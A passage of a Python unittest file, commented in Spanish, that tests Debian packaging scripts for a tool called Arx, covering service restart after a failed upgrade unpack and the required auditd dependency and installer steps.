        self.assertEqual(self.calls(), [])  # sin marca de esta operación no hay nada que reanudar
        self.assertEqual(self.state(), "active")

    def test_a_failed_unpack_starts_again_the_guard_preinst_stopped(self):
        """B71: el unpack falla tras la parada del preinst nuevo; al venir de ≤0.0.8 nadie lo arrancaba."""
        self.assertEqual(self.run_script("preinst", "upgrade", "0.0.8~rc5").returncode, 0)
        self.assertEqual(self.state(), "inactive")
        self.assertEqual(self.run_script("postrm", "abort-upgrade", "0.0.8~rc5").returncode, 0)
        self.assertIn("start arx.service", self.calls())
        self.assertEqual(self.state(), "active")
        self.assertFalse(os.path.exists(self.mark))
        self.state("inactive")
        os.makedirs(os.path.dirname(self.mark), exist_ok=True)
        open(self.mark, "w").close()
        self.flag("start_fails")  # si no arranca, la marca queda para la próxima operación de paquete
        self.assertEqual(self.run_script("postrm", "abort-upgrade", "0.0.8~rc5").returncode, 0)
        self.assertTrue(os.path.exists(self.mark))


class AuditdAlwaysInstalledTests(unittest.TestCase):
    """auditd va siempre con Arx: identidad, señuelos y lecturas denegadas dependen de él."""

    ROOT = os.path.join(os.path.dirname(__file__), "..")

    def read(self, name):
        with open(os.path.join(self.ROOT, name), encoding="utf-8") as f:
            return f.read()

    def test_the_package_depends_on_auditd(self):
        control = self.read("packaging/build-deb.sh").split("cat > \"$PKG/DEBIAN/control\"", 1)[1].split("EOF", 2)[1]
        self.assertIn("Depends: python3 (>= 3.10), auditd\n", control)
        self.assertNotIn("Suggests: auditd", control)

    def test_the_installer_resolves_it_and_asks_about_the_program_once(self):
        import subprocess
        text = self.read("packaging/install.sh")
        self.assertIn('apt-get install -y -qq -o DPkg::Lock::Timeout=120 "$DEB"', text)  # B75: un solo paso de apt
        self.assertNotIn("dpkg -i", text)
        self.assertIn("systemctl enable --now auditd", text)
        self.assertIn("arx telemetry ask || true", text)
        self.assertEqual(subprocess.run(["sh", "-n", os.path.join(self.ROOT, "packaging/install.sh")]).returncode, 0)

    def test_every_lab_that_installs_the_package_provisions_auditd(self):
        import glob
        for path in glob.glob(os.path.join(self.ROOT, "lab", "*.sh")):
            text = open(path, encoding="utf-8").read()
            if "dist/arx_all.deb" in text and "dpkg -i" in text:
                self.assertIn("auditd", text, os.path.basename(path))
        self.assertIn("auditd", self.read("lab/systemd/Dockerfile"))


if __name__ == "__main__":
    unittest.main()
